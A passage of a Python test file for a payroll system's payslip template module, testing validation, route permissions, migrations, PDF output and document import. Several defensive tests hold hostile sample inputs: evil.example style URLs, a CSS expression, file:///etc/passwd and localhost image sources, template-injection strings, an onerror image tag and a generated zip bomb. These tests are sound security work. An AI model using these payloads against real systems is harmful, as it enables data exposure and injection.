    assert (item.gross_pay, item.total_deductions, item.net_pay) == (Decimal("80000"), Decimal("7000"), Decimal("73000"))


def test_bank_routing_rows_are_shown_but_not_mandatory():
    ctx = tpl.sample_context("IN")
    ctx["employee"]["identifiers"] = [{"label": "PAN / Tax ID", "value": "P1"}, {"label": "IFSC", "value": "I1"}]
    labels = [label for label, _v in tpl.mandatory_values(ctx)]
    assert "PAN / Tax ID" in labels and "IFSC" not in labels


def test_designer_statutory_section_is_mandatory():
    lay = tpl.normalize_layout({"sections": [{"key": "statutory", "visible": False}]})
    assert next(x for x in lay["sections"] if x["key"] == "statutory")["visible"] is True
    assert {x["key"]: x for x in tpl.layout_sections()}["statutory"]["mandatory"] is True


def test_word_import_lists_what_must_be_added_before_publishing():
    from tests._payslip_import_fixtures import make_docx
    from app.modules.payroll import payslip_template_import as imp
    notes = imp.docx_to_template(make_docx())["notes"]
    assert any(n.startswith("Before it can be published, add placeholders for:") and "the pay date" in n for n in notes)


def test_field_list_uses_each_countrys_own_line_names(db):
    """Phase 5 (2026-12-26): the mapping list names lines the way the country's payslip does."""
    def labels(c):
        return {x["label"]: x["value"] for x in tpl.mapping_choices(c)}
    assert labels("UK")["PAYE"] == labels("IN")["TDS"] == "deductions_by_code.tds.amount_formatted or empty_text"
    assert "Canada Pension Plan (CPP)" in labels("CA") and "PCB / MTD" in labels("MY")
    assert all(not v.startswith(("{", "%")) for v in labels("DE").values())
    org = _org(db, "TPL_CF")
    assert "IN" in tpl.list_templates(db, org.id)["countryFields"]


def test_tokens_keep_as_text_and_known_placeholders_are_left_alone():
    from app.modules.payroll import payslip_template_import as imp
    html = "<p>{{ employee.name }} {{ Basic Salary }} [[Unknown thing]]</p>"
    tokens = {t["text"]: t for t in imp.find_tokens(html, "IN")}
    assert tokens["employee.name"]["known"] is True and tokens["Basic Salary"]["known"] is False
    out = imp.apply_mapping(html, {"{{ Basic Salary }}": imp.KEEP_AS_TEXT, "[[Unknown thing]]": ""}, "IN")
    assert out == "<p>{{ employee.name }} Basic Salary [[Unknown thing]]</p>"
    with pytest.raises(HTTPException):
        imp.apply_mapping(html, {"[[Not in file]]": "employee.name"}, "IN")


def test_archive_removes_assignments(db):
    org = _org(db, "TPL_ARC")
    item, _run = _payslip(db, org)
    tid = _published(db, org)
    out = tpl.archive_template(db, org.id, tid)
    assert out["assignments"] == []
    with pytest.raises(HTTPException):
        tpl.render_payslip(db, org.id, item.id)
    with pytest.raises(HTTPException) as e:
        tpl.update_template(db, org.id, tid, None, {"name": "x"})
    assert _status(e) == 409


def test_codes_are_unique_per_organisation(db):
    org = _org(db, "TPL_CODE")
    a = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY"})
    b = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY"})
    assert a["code"] != b["code"]
    tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY", "code": "ACME-1"})
    with pytest.raises(HTTPException) as e:
        tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY", "code": "ACME-1"})
    assert _status(e) == 409


# ── route gates ──────────────────────────────────────────────────────────────

def _calls(dependant, seen=None):
    seen = seen if seen is not None else set()
    if id(dependant) in seen:
        return set()
    seen.add(id(dependant))
    out = {dependant.call} if dependant.call is not None else set()
    for sub in dependant.dependencies:
        out |= _calls(sub, seen)
    return out


def _route(path, method):
    matches = [r for r in payroll_router.routes
               if getattr(r, "path", None) == path and method in getattr(r, "methods", set())]
    assert len(matches) == 1, (method, path)
    return matches[0]


def test_template_routes_are_payroll_operator_only_and_writes_need_a_writeable_workspace():
    reads = [("/payroll/payslip-templates", "GET"), ("/payroll/payslip-templates/{template_id}", "GET"),
             ("/payroll/payslip-templates/preview", "POST")]
    writes = [("/payroll/payslip-templates", "POST"), ("/payroll/payslip-templates/import", "POST"),
              ("/payroll/payslip-templates/assignments", "POST"),
              ("/payroll/payslip-templates/assignments/{country}", "DELETE"),
              ("/payroll/payslip-templates/{template_id}", "PUT"),
              ("/payroll/payslip-templates/{template_id}/publish", "POST"),
              ("/payroll/payslip-templates/{template_id}", "DELETE")]
    for path, method in reads + writes:
        calls = _calls(_route(path, method).dependant)
        assert get_current_payroll_operator in calls, (method, path)
        assert get_current_super_admin not in calls, (method, path)
    for path, method in writes:
        names = {getattr(c, "__qualname__", "") for c in _calls(_route(path, method).dependant)}
        assert any("require_writeable_workspace" in n for n in names), (method, path)


def test_static_template_paths_are_declared_before_the_id_path():
    paths = [getattr(r, "path", "") for r in payroll_router.routes]
    by_id = paths.index("/payroll/payslip-templates/{template_id}")
    for static in ("/payroll/payslip-templates/preview", "/payroll/payslip-templates/import",
                   "/payroll/payslip-templates/assignments"):
        assert paths.index(static) < by_id


def test_rendered_payslip_route_matches_the_payslip_read_gate():
    calls = _calls(_route("/payroll/payslips/{payslip_id}/rendered", "GET").dependant)
    baseline = _calls(_route("/payroll/payslips/{payslip_id}", "GET").dependant)
    gate = lambda cs: {c for c in cs if getattr(c, "__name__", "").startswith("get_current")}  # noqa: E731
    assert gate(calls) == gate(baseline)


# ── migration ────────────────────────────────────────────────────────────────

def test_migration_downgrades_and_upgrades_cleanly_on_sqlite():
    import importlib.util
    from pathlib import Path
    from alembic.operations import Operations
    from alembic.runtime.migration import MigrationContext
    from sqlalchemy import create_engine, inspect
    from sqlalchemy.pool import StaticPool
    from app.database import Base
    import app.modules.organizations.models  # noqa: F401
    import app.modules.auth.models  # noqa: F401
    import app.modules.payroll.models  # noqa: F401

    path = Path(__file__).resolve().parents[1] / "alembic" / "versions" / "f3a9c1d7e2b4_payslip_templates.py"
    spec = importlib.util.spec_from_file_location("_mig_f3a9", path)
    mig = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mig)
    assert mig.down_revision == "efc56f3235e2"

    engine = create_engine("sqlite:///:memory:", poolclass=StaticPool)
    Base.metadata.create_all(engine)
    names = {"payroll_payslip_templates", "payroll_payslip_template_versions", "payroll_payslip_template_assignments"}

    def run(fn):
        with engine.begin() as conn:
            with Operations.context(MigrationContext.configure(conn)):
                fn()

    run(mig.downgrade)
    insp = inspect(engine)
    assert not names & set(insp.get_table_names())
    assert "template_version_id" not in {c["name"] for c in insp.get_columns("payslip_items")}
    run(mig.upgrade)
    run(mig.upgrade)   # idempotent
    insp = inspect(engine)
    assert names <= set(insp.get_table_names())
    assert "template_version_id" in {c["name"] for c in insp.get_columns("payslip_items")}
    engine.dispose()


# ── placeholder checks (N2) ──────────────────────────────────────────────────

@pytest.mark.parametrize("html, bad", [
    ("<p>{{ employee_name }}</p>", "employee_name"),
    ("<p>{{ employee.salary }}</p>", "employee.salary"),
    ("<p>{{ totals.net }}</p>", "totals.net"),
    ("{% for line in earnings %}{{ line.amt }}{% endfor %}", "line.amt"),
    ("{% for i in employee.identifiers %}{{ i.number }}{% endfor %}", "i.number"),
    ("<p>{{ net_pay }}</p>", "net_pay"),
])
def test_unknown_placeholders_are_refused_by_name(html, bad):
    with pytest.raises(HTTPException) as e:
        tpl.validate_template(html, "")
    assert _status(e) == 400 and bad in e.value.detail


def test_known_placeholders_loops_sets_and_string_methods_are_accepted():
    html = ("{% set title = 'Payslip' %}<h1>{{ title }} {{ company.name | upper }}</h1>"
            "<p>{{ employee.name.title() }} {{ payroll.period }} {{ currency.symbol }}</p>"
            "{% for line in earnings %}{{ loop.index }} {{ line.label }} {{ line.amount_formatted }}{% endfor %}"
            "{% for line in deductions %}{{ line.label }}{% endfor %}{{ earnings[0].label }}"
            "{% for i in employee.identifiers %}{{ i.label }}: {{ i.value }}{% endfor %}"
            "{% if config.showNetInWords %}{{ totals.net_pay_in_words }}{% endif %}"
            "<b>{{ totals.net_pay_formatted }}</b>{{ disclaimer }}{{ generated_on }}" + _MANDATORY)
    fragment, _css, warnings = tpl.validate_template(html, "")
    assert warnings == []
    tpl.preview(html, "", None, "IN")


def test_a_static_template_saves_with_warnings_but_cannot_be_published(db):
    org = _org(db, "TPL_STATIC")
    static = "<h1>Payslip</h1><p>John Doe</p><p>Net pay: 50,000</p>"
    t = tpl.create_template(db, org.id, None, {"name": "Static", "htmlContent": static, "cssContent": ""})
    assert len(t["warnings"]) == len(tpl.REQUIRED_PLACEHOLDERS)
    with pytest.raises(HTTPException) as e:
        tpl.publish_template(db, org.id, t["id"], None)
    assert _status(e) == 409
    for what in ("the employee's name", "net pay", "the earnings lines", "the deduction lines", "the pay date",
                 "gross pay", "the country's statutory identifiers"):
        assert what in e.value.detail
    # Once the data placeholders are added, it publishes.
    tpl.update_template(db, org.id, t["id"], None, {"htmlContent": _GOOD + "{{ totals.net_pay_formatted }}"})
    assert tpl.publish_template(db, org.id, t["id"], None)["activeVersion"]["versionNumber"] == 1


@pytest.mark.parametrize("html", [
    "<div style=\"background:url(https://evil.example/p.gif)\">x</div>",
    "<div style='background-image: url(//evil.example/p.gif)'>x</div>",
    "<div style=\"width: expression(alert(1))\">x</div>",
])
def test_external_urls_in_style_attributes_are_refused(html):
    with pytest.raises(HTTPException) as e:
        tpl.validate_template(html + _GOOD, "")
    assert _status(e) == 400


def test_data_uri_in_style_attribute_is_allowed():
    tpl.validate_template("<div style=\"background:url(data:image/png;base64,AA)\">x</div>" + _GOOD, "")


# ── PDF output (xhtml2pdf) ───────────────────────────────────────────────────

def _pdf_text(pdf: bytes) -> str:
    import io
    from pypdf import PdfReader
    assert pdf[:4] == b"%PDF"
    return "".join(page.extract_text() for page in PdfReader(io.BytesIO(pdf)).pages)


@pytest.mark.parametrize("key", list(tpl.STARTERS))
def test_every_starter_produces_a_sample_pdf_with_its_amounts(key):
    s = tpl.STARTERS[key]
    text = _pdf_text(tpl.preview_pdf(s["html"], s["css"], s["configuration"], "IN"))
    assert "Sample Employee" in text and "69,600.00" in text and "12,400.00" in text


def test_downloaded_payslip_uses_the_template_when_one_applies(db):
    org = _org(db, "TPL_PDF")
    item, _run = _payslip(db, org)
    standard = _pdf_text(service.generate_payslip_pdf_bytes(db, item.id, org.id))
    assert "Salary Month" in standard                       # the standard reportlab layout
    _published(db, org)
    templated = _pdf_text(service.generate_payslip_pdf_bytes(db, item.id, org.id))
    assert "Salary Month" not in templated
    assert "Asha Rao" in templated and "73,000.00" in templated and "Gross Earnings" in templated


def test_failed_payslip_still_downloads_the_standard_blocked_pdf(db):
    org = _org(db, "TPL_PDF_FAIL")
    item, _run = _payslip(db, org, status="Failed")
    _published(db, org)
    assert tpl.template_pdf_or_none(db, item.id, org.id) is None
    assert service.generate_payslip_pdf_bytes(db, item.id, org.id)[:4] == b"%PDF"


def test_a_template_engine_failure_falls_back_to_the_standard_pdf(db, monkeypatch):
    org = _org(db, "TPL_PDF_BOOM")
    item, _run = _payslip(db, org)
    _published(db, org)

    def boom(*_a, **_k):
        raise tpl.PdfRenderError("engine exploded")

    monkeypatch.setattr(tpl, "html_to_pdf", boom)
    text = _pdf_text(service.generate_payslip_pdf_bytes(db, item.id, org.id))
    assert "Salary Month" in text


def test_another_orgs_payslip_never_gets_a_template_pdf(db):
    org_a, org_b = _org(db, "TPL_PDF_A"), _org(db, "TPL_PDF_B")
    item_a, _run = _payslip(db, org_a)
    _published(db, org_a)
    assert tpl.template_pdf_or_none(db, item_a.id, org_b.id) is None


def test_evaluation_workspace_template_pdf_has_no_watermark(db):
    # The free-trial watermark was removed (2026-12-02): a trial's payslip
    # looks exactly like a paying organization's.
    org = _org(db, "TPL_PDF_EVAL")
    org.workspace_type = "EVALUATION"
    db.commit()
    item, _run = _payslip(db, org)
    _published(db, org)
    text = _pdf_text(tpl.template_pdf_or_none(db, item.id, org.id))
    assert "EVALUATION" not in text and "PREVIEW" not in text
    rendered = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert "EVALUATION ONLY" not in rendered


def test_pdf_engine_reads_no_local_file_and_no_url(caplog):
    body = '<p>x</p><img src="file:///etc/passwd"><img src="https://example.com/p.png">' \
           '<img src="http://127.0.0.1/p.png">'
    pdf = tpl.html_to_pdf(body, "", tpl.DEFAULT_CONFIG)
    assert pdf[:4] == b"%PDF"
    assert "refused to load 3 resource(s)" in caplog.text


def test_preview_pdf_route_is_payroll_operator_only():
    calls = _calls(_route("/payroll/payslip-templates/preview-pdf", "POST").dependant)
    assert get_current_payroll_operator in calls and get_current_super_admin not in calls


# ── countries: only the organisation's own (P1b) ─────────────────────────────

def _add_country(db, org, code, status="ACTIVE"):
    from app.modules.billing.models import OrganizationJurisdiction
    db.add(OrganizationJurisdiction(organization_id=org.id, country_code=code, status=status, is_primary=False))
    db.commit()


def test_single_country_org_lists_only_its_country_and_refuses_others(db):
    org = _org(db, "TPL_C1")
    data = tpl.list_templates(db, org.id)
    assert [c["code"] for c in data["countries"]] == ["IN"] and data["singleCountry"] is True
    t = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY"})
    tpl.publish_template(db, org.id, t["id"], None)
    for country in ("BR", "PL", "JP"):
        with pytest.raises(HTTPException) as e:
            tpl.assign_template(db, org.id, None, t["id"], country)
        assert _status(e) == 400 and "doesn't run payroll" in e.value.detail
    assert tpl.assign_template(db, org.id, None, t["id"], "ALL")["assignments"][0]["country"] == "ALL"
    # Listed in priority order (most specific first): the country, then the organisation default.
    assert [a["country"] for a in tpl.assign_template(db, org.id, None, t["id"], "IN")["assignments"]] == ["IN", "ALL"]


def test_multi_country_org_lists_each_of_its_countries(db):
    org = _org(db, "TPL_C2")
    _add_country(db, org, "UK")
    _add_country(db, org, "DE", status="OVER_LIMIT")     # paused, but payslips exist
    data = tpl.list_templates(db, org.id)
    assert [c["code"] for c in data["countries"]] == ["IN", "UK", "DE"] and data["singleCountry"] is False
    assert {c["code"]: c["status"] for c in data["countries"]}["DE"] == "OVER_LIMIT"
    t = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY"})
    tpl.publish_template(db, org.id, t["id"], None)
    tpl.assign_template(db, org.id, None, t["id"], "GB")          # GB is the UK
    assert [a["country"] for a in tpl.list_templates(db, org.id)["assignments"]] == ["UK"]


def test_removed_country_is_not_offered_but_its_assignment_still_works_and_can_be_removed(db):
    from app.modules.billing.models import OrganizationJurisdiction
    org = _org(db, "TPL_C3")
    _add_country(db, org, "UK")
    item, _run = _payslip(db, org, country="UK")
    t = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY"})
    tpl.publish_template(db, org.id, t["id"], None)
    tpl.assign_template(db, org.id, None, t["id"], "UK")
    db.query(OrganizationJurisdiction).filter_by(organization_id=org.id, country_code="UK").update({"status": "REMOVED"})
    db.commit()
    data = tpl.list_templates(db, org.id)
    assert "UK" not in [c["code"] for c in data["countries"]]
    assert data["assignments"][0]["countryInactive"] is True
    assert tpl.render_payslip(db, org.id, item.id)["metadata"]["templateId"] == t["id"]
    assert tpl.unassign(db, org.id, "UK")["assignments"] == []


def test_template_written_for_country_must_be_the_orgs_own(db):
    org = _org(db, "TPL_C4")
    with pytest.raises(HTTPException) as e:
        tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY", "country": "MX"})
    assert _status(e) == 400
    t = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY", "country": "IN"})
    with pytest.raises(HTTPException):
        tpl.update_template(db, org.id, t["id"], None, {"country": "BR"})


def test_preview_uses_only_the_orgs_countries_for_sample_data(db):
    org = _org(db, "TPL_C5")
    s = tpl.STARTERS["CLASSIC_NAVY"]
    html = tpl.preview(s["html"], s["css"], None, "JP", db=db, organization_id=org.id)["renderedHtml"]
    assert "\u20b9" in html and "\u00a5" not in html            # rupee sample, not yen: org is India-only


# ── Phase 2: Word (.docx) import ─────────────────────────────────────────────

def test_word_import_repairs_split_placeholders_drops_links_and_repeats_line_rows():
    from tests._payslip_import_fixtures import make_docx
    from app.modules.payroll import payslip_template_import as imp
    out = imp.docx_to_template(make_docx())
    html = out["htmlContent"]
    assert "{{ employee.name }}" in html and "href" not in html and "our website" in html
    assert "{% for earning in earnings %}<tr>" in html and "{% for deduction in deductions %}<tr>" in html
    assert html.count("{% for earning in earnings %}") == 1
    rendered = tpl.preview(html, out["cssContent"], None, "IN")["renderedHtml"]
    for label in ("Basic Salary", "House Rent Allowance", "Special Allowance", "Income Tax", "Provident Fund"):
        assert label in rendered


@pytest.mark.parametrize("data", [b"not a zip at all", b"\xd0\xcf\x11\xe0 old binary .doc"])
def test_word_import_refuses_files_that_are_not_docx(data):
    from app.modules.payroll import payslip_template_import as imp
    with pytest.raises(HTTPException) as e:
        imp.docx_to_template(data)
    assert _status(e) == 400


def test_word_import_refuses_a_zip_bomb():
    import io
    import zipfile
    from app.modules.payroll import payslip_template_import as imp
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("word/document.xml", "<x/>")
        z.writestr("word/media/huge.bin", b"\0" * (imp.MAX_DOCX_UNZIPPED_BYTES + 1))
    with pytest.raises(HTTPException) as e:
        imp.docx_to_template(buf.getvalue())
    assert _status(e) == 400 and "too large" in e.value.detail


# ── Phase 3: PDF design-match import ─────────────────────────────────────────

def test_pdf_analysis_finds_colour_logo_title_fields_sections_and_footer():
    from tests._payslip_import_fixtures import make_payslip_pdf
    from app.modules.payroll import payslip_template_import as imp
    a = imp.analyze_pdf(make_payslip_pdf())
    assert a["primaryColor"].startswith("#0F7") and a["logoDataUri"].startswith("data:image/png;base64,")
    assert a["title"] == "SALARY SLIP" and a["layout"] == "side" and a["pageImage"].startswith("data:image/png")
    found = {f["placeholder"]: f["label"] for f in a["fields"]}
    for key in ("employee.name", "employee.id", "employee.department", "employee.designation",
                "employee.identifiers", "payroll.period", "employee.bank_name", "employee.bank_account"):
        assert key in found
    assert a["sections"]["netLabel"] == "Net Salary" and a["sections"]["showNetInWords"] is True
    assert "system generated" in a["disclaimer"]


def test_pdf_built_template_is_valid_publishable_and_uses_the_pdf_wording(db):
    from tests._payslip_import_fixtures import make_payslip_pdf
    from app.modules.payroll import payslip_template_import as imp
    org = _org(db, "TPL_PDFIMP")
    item, _run = _payslip(db, org)
    built = imp.build_from_analysis({**imp.analyze_pdf(make_payslip_pdf()), "includeLogo": True})
    t = tpl.create_template(db, org.id, None, {"name": "From PDF", **built})
    assert t["warnings"] == []
    tpl.publish_template(db, org.id, t["id"], None)
    tpl.assign_template(db, org.id, None, t["id"], None)
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert "SALARY SLIP" in html and "Net Salary" in html and "73,000.00" in html and "Asha Rao" in html
    assert "Basic Salary" in html                          # lines come from the payslip, not the PDF


def test_pdf_text_can_never_become_template_code():
    from app.modules.payroll import payslip_template_import as imp
    built = imp.build_from_analysis({
        "title": "{{ company.__class__ }}<script>",
        "fields": [{"placeholder": "employee.name", "label": "{% for x in range(10) %}<img src=x onerror=1>",
                    "include": True}],
        "sections": {"netLabel": "{{ 7*7 }}"},
        "logoDataUri": "https://evil.example/logo.png",
    })
    fragment, _css, _w = tpl.validate_template(built["htmlContent"], built["cssContent"])
    assert "<script" not in fragment and "<img src=x" not in fragment and "evil.example" not in fragment
    rendered = tpl.preview(built["htmlContent"], built["cssContent"], None, "IN")["renderedHtml"]
    assert "7*7" in rendered and "49" not in rendered.split("ps-net-title")[1][:40] and "for x in range" in rendered


@pytest.mark.parametrize("payload, message", [
    (b"%PDF-1.4 garbage that is not really a pdf", "could not be read"),
    (b"GIF89a not a pdf", "not a PDF"),
])
def test_pdf_analysis_refuses_unreadable_or_non_pdf_files(payload, message):
    from app.modules.payroll import payslip_template_import as imp
    with pytest.raises(HTTPException) as e:
        imp.analyze_pdf(payload)
    assert _status(e) == 400 and message in e.value.detail


def test_pdf_analysis_refuses_a_scanned_pdf_without_text():
    from tests._payslip_import_fixtures import make_payslip_pdf
    from app.modules.payroll import payslip_template_import as imp
    with pytest.raises(HTTPException) as e:
        imp.analyze_pdf(make_payslip_pdf(with_text=False))
    assert _status(e) == 400 and "scanned" in e.value.detail


def test_pdf_analysis_refuses_long_documents():
    import io
    from reportlab.pdfgen import canvas
    from app.modules.payroll import payslip_template_import as imp
    buf = io.BytesIO()
    c = canvas.Canvas(buf)
    for _ in range(imp.MAX_PDF_PAGES + 1):
        c.drawString(50, 750, "Employee Name: Someone and some more words here")
        c.showPage()
    c.save()
    with pytest.raises(HTTPException) as e:
        imp.analyze_pdf(buf.getvalue())
    assert _status(e) == 400 and "pages" in e.value.detail


def test_import_routes_are_payroll_operator_only():
    for path in ("/payroll/payslip-templates/import-pdf/analyze", "/payroll/payslip-templates/import-pdf/create",
                 "/payroll/payslip-templates/import/analyze"):
        calls = _calls(_route(path, "POST").dependant)
        assert get_current_payroll_operator in calls and get_current_super_admin not in calls
    names = {getattr(c, "__qualname__", "") for c in
             _calls(_route("/payroll/payslip-templates/import-pdf/create", "POST").dependant)}
    assert any("require_writeable_workspace" in n for n in names)
